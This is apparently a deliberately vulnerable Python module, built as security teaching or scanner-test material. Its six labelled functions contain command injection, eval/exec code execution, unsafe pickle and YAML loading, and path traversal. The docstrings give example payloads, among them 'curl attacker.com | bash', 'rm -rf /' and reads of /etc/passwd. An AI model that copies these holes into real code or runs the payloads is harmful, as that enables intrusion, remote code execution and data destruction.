import os
import subprocess
import pickle
import base64
import yaml
import tempfile

# ─────────────────────────────────────────────────────────────
# VULNERABILITY 1: Command Injection via shell=True
# ─────────────────────────────────────────────────────────────
def ping_server(host: str) -> str:
    """
    Command injection: host is passed directly into a shell command.
    Payload: 8.8.8.8; cat /etc/passwd
    """
    command = f"ping -c 1 {host}"
    try:
        result = subprocess.check_output(command, shell=True, text=True, stderr=subprocess.STDOUT)
        return result
    except subprocess.CalledProcessError as e:
        return e.output

# ─────────────────────────────────────────────────────────────
# VULNERABILITY 2: Remote Code Execution via eval()
# ─────────────────────────────────────────────────────────────
def process_data(data: str):
    """
    RCE: eval() executes arbitrary Python passed by the user.
    Payload: __import__('os').system('rm -rf /')
    """
    try:
        return eval(data)
    except Exception as e:
        return str(e)

# ─────────────────────────────────────────────────────────────
# VULNERABILITY 3: Remote Code Execution via exec()
# ─────────────────────────────────────────────────────────────
def run_script(code: str):
    """
    RCE: exec() runs arbitrary multi-line Python code from user input.
    Payload: import os; os.system('curl attacker.com | bash')
    """
    local_vars = {}
    try:
        exec(code, {}, local_vars)
        return local_vars
    except Exception as e:
        return {"error": str(e)}

# ─────────────────────────────────────────────────────────────
# VULNERABILITY 4: Insecure Deserialization via pickle
# ─────────────────────────────────────────────────────────────
def load_user_session(session_b64: str):
    """
    Pickle deserialization of untrusted data allows arbitrary code execution.
    A malicious pickle payload can spawn a reverse shell.
    """
    try:
        raw = base64.b64decode(session_b64)
        session = pickle.loads(raw)   # Never deserialize untrusted pickle data!
        return session
    except Exception as e:
        return {"error": str(e)}

def save_user_session(data: dict) -> str:
    """Serializes session to pickle/base64 (attacker can forge this)."""
    return base64.b64encode(pickle.dumps(data)).decode()

# ─────────────────────────────────────────────────────────────
# VULNERABILITY 5: Unsafe YAML load (arbitrary code execution)
# ─────────────────────────────────────────────────────────────
def parse_config(yaml_str: str):
    """
    yaml.load() without Loader=yaml.SafeLoader allows Python object instantiation.
    Payload: !!python/object/apply:os.system ['id']
    """
    try:
        return yaml.load(yaml_str)   # Should use yaml.safe_load()
    except Exception as e:
        return {"error": str(e)}

# ─────────────────────────────────────────────────────────────
# VULNERABILITY 6: Path Traversal via unsanitized filename
# ─────────────────────────────────────────────────────────────
BASE_DIR = "/app/uploads"

def read_file(filename: str) -> str:
    """
    Path traversal: filename not sanitized.
    Payload: ../../etc/passwd  or  ../../app/auth.py
    """
    filepath = os.path.join(BASE_DIR, filename)
    # No check that filepath is under BASE_DIR
    try:
        with open(filepath, "r") as f:
            return f.read()
    except Exception as e:
        return str(e)

def write_file(filename: str, content: str):
    """
    Path traversal + arbitrary file write.
    Attacker can write anywhere the process has permissions.
    """
    filepath = os.path.join(BASE_DIR, filename)
    try:
        with open(filepath, "w") as f:
            f.write(content)
        return {"written": filepath}
    except Exception as e:
        return str(e)
